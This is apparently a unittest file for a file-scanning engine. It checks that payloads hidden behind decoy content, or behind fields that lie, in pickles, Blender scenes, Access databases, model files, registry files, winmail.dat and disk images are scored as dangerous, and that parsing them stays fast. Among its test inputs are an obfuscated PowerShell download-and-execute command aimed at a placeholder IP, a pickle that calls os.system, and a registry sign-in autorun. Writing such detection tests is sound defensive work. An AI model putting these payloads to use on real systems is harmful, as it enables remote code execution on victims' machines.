# SPDX-License-Identifier: GPL-3.0-or-later
# Copyright (C) 2026 Riza Karlsen
"""Disk images, saved Python objects, scenes, databases, registry files and winmail.dat with a heap of harmless things in front of the one that
counts, with fields that lie, or made to take long. Everything is made in memory from the harmless samples of the other tests and only read."""
import base64
import hashlib
import json
import marshal
import struct
import time
import unittest
import zlib

from tests import _env  # noqa: F401
import blendfile
import diskimage
import embedded
import engine as E
import modelcode
import pickled
import regfile
import tnef
import udffile
import wimfile
from tests import test_access_files as TA, test_loaded_files as TL, test_model_code as TM, test_more_containers as C, test_rarer_kinds as R
from tests import test_regfile as TR, test_tnef as TT, test_udf_images as TU
from tests.test_attached_files import SCRIPT

P = lambda s: s.replace('~~', '')                       # noqa: E731
text = TL.text
COMMAND = P('pow~~ershell.exe -w hid~~den -c "I~~EX (New-Object Net.Web~~Client).Down~~loadStr~~ing(\'http://203.0.113.7/a\')"')


def rate(name, data):
    r = E.new_result('C:\\x\\' + name)
    r['name'] = name
    E.analyze_blob(r, name, data, E.new_ctx(), 0)
    E.finalize(r)
    return r


def call(module, name, *args):
    return text(module) + text(name) + b'\x93(' + b''.join(map(text, args)) + b'tR0'


RUN = call('os', P('sys~~tem'), 'echo hello')


class Found(unittest.TestCase):
    def high(self, name, data, least=45):
        r = rate(name, data)
        self.assertGreaterEqual(r['score'], least, (name, r['reasons'][:3]))
        return r

    def test_saved_python_objects(self):
        for front in (call('os', 'putenv', 'a', 'b') * 250, b'N.' + b'\x80\x04N.' * 60 + b'\x80\x04'):
            self.high('a.pkl', b'\x80\x04' + front + RUN + b'N.')
        # the name of the function comes from another call
        made = text('builtins') + text('str') + b'\x93(' + text('a') + b'tR'
        self.high('a.pkl', b'\x80\x04' + text('os') + made + b'\x93(' + text('echo hello') + b'tR.')
        self.high('a.pkl', b'\x80\x04' + text('builtins') + text('getattr') + b'\x93(' + text('os') + made + b'tR.')

    def test_ordinary_names_in_saved_objects(self):
        # a method is saved as getattr(the object, its name), and the object can come from a call
        owner = text('collections') + text('OrderedDict') + b'\x93)R'
        r = rate('a.pkl', b'\x80\x04' + text('builtins') + text('getattr') + b'\x93(' + owner + text('items') + b'tR.')
        self.assertEqual(r['score'], 0, r['reasons'])

    def test_scenes(self):
        some = [b'\0\0__import__("math").pi+%d\0' % k for k in range(60)]
        self.high('a.blend', TL.scene(TL.RIG, other=some + [b'\0\0__import__("os").getcwd()\0']))
        self.assertEqual(rate('a.blend', TL.scene(TL.RIG, other=some))['score'], 0)
        # lines that claim to be records
        b, at = TL.scene(TL.Scenes.BAD), 12
        out = b[:12]
        while at < len(b):
            mark, size, old, kind, n = struct.unpack_from('<4siQii', b, at)
            out += struct.pack('<4siQii', mark, size, old, kind or mark == b'DATA', n) + b[at + 24:at + 24 + size]
            at += 24 + size
        self.high('a.blend', out)

    def test_databases(self):
        def access(*values):
            m = TA.Maker()
            for v in values:
                m.value(v.encode('utf-16-le'))
            return m.done()
        some = ['cmd.exe /c dir folder%03d' % k for k in range(250)]
        for values in (some + [COMMAND], ['\0'.join(some[:30] + [COMMAND])], ['x' * 70000 + '\0' + COMMAND]):
            self.high('a.accdb', access(*values))
        m = TA.Maker(1)
        for k in range(5):
            m.project(TA.J.OLE + bytes(700), 510)
            for i in (-1, -2):
                m.pages[i] = m.pages[i][:4] + struct.pack('<I', 100 + k) + m.pages[i][8:]
        m.project(TA.J.OLE + bytes(600) + '_VBA_PROJECT'.encode('utf-16-le') + bytes(500) + TA.module(TA.BAD) + bytes(3000))
        self.high('a.mdb', m.done())

    def test_layers_of_models(self):
        bad = TM.keras3(TM.BAD['a command'])
        self.high('a.json', b'["Lambda", ' + (b'"4w' + b'A' * 60 + b'", ') * 210 + bad + b']')
        words = ''.join("'t%05d'," % k for k in range(6000))
        f = compile(TM.BAD['a command'].replace('or x', 'or (x, [' + words + '])'), '<lambda>', 'eval').co_consts[0]
        self.high('a.json', json.dumps({'class_name': 'Lambda', 'code': base64.b64encode(marshal.dumps(f)).decode()}).encode())

    def test_templates_of_models(self):
        bad, key = TM.OUT[0], b'tokenizer.chat_template'
        one = struct.pack('<Q', len(key)) + key + struct.pack('<IQ', 8, 2) + b'ok'
        b = TM.gguf(bad)
        for data in (b[:24] + one * 60 + b[24:], TM.gguf(bad + ' ' * (5 << 20)), TM.gguf(bad, key + b'.tool-use')):
            self.high('a.gguf', data)
        self.high('a.jinja', (P('__glo~~bals__ ') * 2100 + bad).encode())
        self.high('a.jinja', bad.replace('{{ ', '{{' + ' ' * 5000).encode())

    def test_registry_files(self):
        key, value = map(P, TR.HIGH['a shell at sign-in'])
        data = ','.join('%02x' % x for x in (value.partition('=')[2].strip('"') + '\0').encode('utf-16-le'))
        front = 'Windows Registry Editor Version 5.00\n\n[HKEY_CURRENT_USER\\Software\\A]\n'
        last = key + '\n"a"=hex(1):' + data + '\n'
        for b in (front + ''.join('"a%d"=dword:1\n' % k for k in range(20010)) + last, front + last.replace(key, key + ' ; x'),
                  front + '; C:\\folder\\\n' + last, front + last[:-21] + '\\ ; x\n; y\n\n  ' + last[-21:]):
            self.high('a.reg', b.encode(), 60)
        self.assertEqual(regfile.entries(key + '\n"' + 'n' * 1200 + '"="x"\n')[0][2:], ('REG_SZ', 'x'))

    def test_winmail(self):
        def winmail(*props):
            return tnef.START + b'\1\0' + TT.part(1, 0x00089006, b'\0\0\1\0') + TT.part(2, 0x00069002, bytes(14)) + TT.part(
                2, 0x00069005, struct.pack('<I', len(props)) + b''.join(x + bytes(-len(x) % 4) for x in props))
        name, data = TT.text(0x3707001F, 'run.ps1'.encode('utf-16-le') + b'\0\0'), TT.text(0x37010102, SCRIPT)
        self.high('winmail.dat', winmail(name, TT.text(0x37010102, b'hello'), data))
        self.high('winmail.dat', winmail(TT.text(0x3704001E, b'run.ps1\0'), data))
        odd = struct.pack('<I', 0x30010099) + TT.text(0x30010102, TT.text(0x37010102, b'hello') + TT.text(0x3707001F, 'a.txt'.encode('utf-16-le')))
        self.assertTrue(rate('winmail.dat', winmail(odd, name, data))['incomplete'])

    def test_disks(self):
        back = C.fat_volume({'run.bat': C.BAD.encode()})
        # the first sector is the start of a harmless volume and holds a table of partitions as well
        front = bytearray(C.fat_volume({'readme.txt': C.GOOD}))
        struct.pack_into('<BxxxBxxxII', front, 446, 0x80, 1, len(front) // 512, len(back) // 512)
        self.high('a.vhd', C.vhd_fixed(bytes(front) + back))
        # the partition stands in line 200 of its table
        plain = C.gpt(back)
        head, line, table = bytearray(plain[512:1024]), bytearray(plain[1024:1152]), bytearray(256 * 128)
        struct.pack_into('<QQ', line, 32, 68, 68 + len(back) // 512 - 1)
        struct.pack_into('<II', head, 80, 256, 128)
        table[200 * 128:201 * 128] = line
        self.high('a.vhd', C.vhd_fixed(plain[:512] + bytes(head) + bytes(table) + bytes(1024) + back + bytes(512)))

    def test_deep_folders_of_a_windows_image(self):
        tree = {'run.ps1': SCRIPT}
        for _ in range(11):
            tree = {'x' * 200: tree}
        self.high('a.wim', R.wim({**tree, 'readme.txt': b'hello'}))

    def test_a_second_list_that_cannot_be_read_is_said(self):
        b = TU.image({'readme.txt': b'hello'}) + bytes(2048 * 60)
        self.assertFalse(rate('a.iso', b)['incomplete'])
        at = len(b) // 2048 - 30
        self.assertTrue(rate('a.iso', b + TU.tagged(2, struct.pack('<IIII', 16 * 2048, at, 16 * 2048, at), 2048))['incomplete'])


class Time(unittest.TestCase):
    def quick(self, f, most=4.0):
        t = time.monotonic()
        got = f()
        self.assertLess(time.monotonic() - t, most)
        return got

    def test_lists_of_lists(self):
        b = b'\x80\x04)\x85q\x00'
        for k in range(4):                              # (each more would take sixty times as long)
            b += b'(' + (b'h' + bytes([k])) * 60 + b'tq' + bytes([k + 1])
        b += b'00000' + text('os') + text(P('sys~~tem')) + b'\x93h\x04\x85R.'
        self.assertEqual([x[1] for x in self.quick(lambda: pickled.Walk(b), 1.5).calls], ['runs'])

    def test_marks_without_code(self):
        self.quick(lambda: modelcode.layers(b'"Lambda"' + b'"4w ' * 1_500_000))

    def test_a_long_row_of_underscores_in_a_scene(self):
        self.quick(lambda: blendfile.formulas(b'_' * 6_000_000))

    def test_the_same_pictures_again_and_again(self):
        def chunk(k, d):
            return struct.pack('>I', len(d)) + k + d + struct.pack('>I', zlib.crc32(k + d))
        out = []
        for n in range(30):
            data = zlib.compress(bytes(4001 * 4000 - 1) + bytes([n]), 9)
            out.append('"' + base64.b64encode(b'\x89PNG\r\n\x1a\n' + chunk(b'IHDR', struct.pack('>IIBBBBB', 4000, 4000, 8, 0, 0, 0, 0)) + chunk(b'IDAT', data)
                                              + chunk(b'IEND', b'')).decode() + '"')
        t = '\n'.join(out)
        self.assertLess(len(self.quick(lambda: embedded.without(t.lower(), t.encode()), 10)), len(t) * 0.95)
        t = '\n'.join(out[:3] * 100)                    # (one that comes again takes nothing)
        self.assertLess(len(self.quick(lambda: embedded.without(t.lower(), t.encode()))), 1000)

    def test_rows_that_many_entries_share(self):
        def entry(below, size=0, streams=0):
            d = struct.pack('<IiQ', 0x10, -1, below) + bytes(72) + struct.pack('<HHH', streams, 0, 2) + b'a\0\0\0'
            return struct.pack('<Q', size or 112) + d.ljust(104, b'\0')
        n, rows = 1000, struct.pack('<QQ20sH', 48, 0, bytes(20), 2).ljust(48, b'\0') * 20000
        first = 8 + 112 + 8 + 112 * n + 8
        meta = struct.pack('<II', 8, 0) + entry(128) + bytes(8) + b''.join(entry(first + 112 * k) for k in range(n)) + bytes(8)
        meta += b''.join(entry(0, 112 * (n - k), 20000) for k in range(n)) + rows + bytes(8)
        table = struct.pack('<QQQ', len(meta) | 2 << 56, 208, len(meta)) + struct.pack('<HI', 1, 1) + hashlib.sha1(meta).digest()
        head = (b'MSWIM\0\0\0' + struct.pack('<IIII', 208, 0x10D00, 0, 32768) + b'\1' * 16 + struct.pack('<HHI', 1, 1, 1)
                + struct.pack('<QQQ', len(table) | 2 << 56, 208 + len(meta), len(table))).ljust(208, b'\0')
        self.assertTrue(self.quick(lambda: wimfile.files_in(head + meta + table))[1])

    def test_a_file_table_that_names_one_place_again_and_again(self):
        boot = bytearray(4096)
        boot[3:11] = b'NTFS    '
        struct.pack_into('<HB', boot, 11, 512, 8)
        struct.pack_into('<QQQ', boot, 40, 1 << 20, 1, 1)
        boot[64], boot[510:512] = 0xf6, b'\x55\xaa'

        def record(runs, size):
            b = bytearray(1024)
            body = C._ntfs_attr(0x80, runs=runs, real=size) + b'\xff\xff\xff\xff\0\0\0\0'
            b[:4], b[56:56 + len(body)] = b'FILE', body
            struct.pack_into('<HH', b, 4, 48, 3)
            struct.pack_into('<HHHHII', b, 16, 1, 1, 56, 1, 56 + len(body), 1024)
            b[48:54] = b'\x11\x01' + b[510:512] + b[1022:1024]
            b[510:512] = b[1022:1024] = b'\x11\x01'
            return bytes(b)
        table = record(b'\x11\x01\x01\x11\x40\x01' + b'\x11\x40\x00' * 250, 40 << 20)
        disk = C.mbr(bytes(boot) + table.ljust(4096, b'\0') + record(b'\x11\x01\x00' * 280, 4096) * 256, 7)
        self.quick(lambda: diskimage.files_in(C.vhd_fixed(disk)))

    def test_a_file_in_very_many_pieces_with_many_names(self):
        v = udffile._Volume.__new__(udffile._Volume)
        v.data, v.cut, v.records, v.left, v.root = b'', False, 0, 1 << 20, (0, 0)
        fid = TU.fid('a', 4)
        v.data, pieces = fid * 12000, [(0, 2048)] * 20000
        v.entry = lambda block, ref: (4, [(0, len(v.data))], len(v.data), 0) if not block else (5, list(pieces), 1, 9)
        out = self.quick(v.files)
        self.assertLess(sum(len(x[1]) for x in out), 1_000_000)
        self.assertTrue(v.cut)

    def test_long_keys_in_a_registry_file(self):
        found = [('HKCU\\' + 'Ab ' * 300, 'a%d' % k, 'REG_DWORD', '1') for k in range(20000)] + [('HKCU\\B', 'b', 'REG_SZ', 'hello there')]
        some, whole = regfile.most_telling(found)
        self.assertFalse(whole)
        self.assertEqual(some[0][3], 'hello there')
        self.assertLess(sum(map(len, regfile.commands(some))), 5 << 20)


if __name__ == '__main__':
    unittest.main()
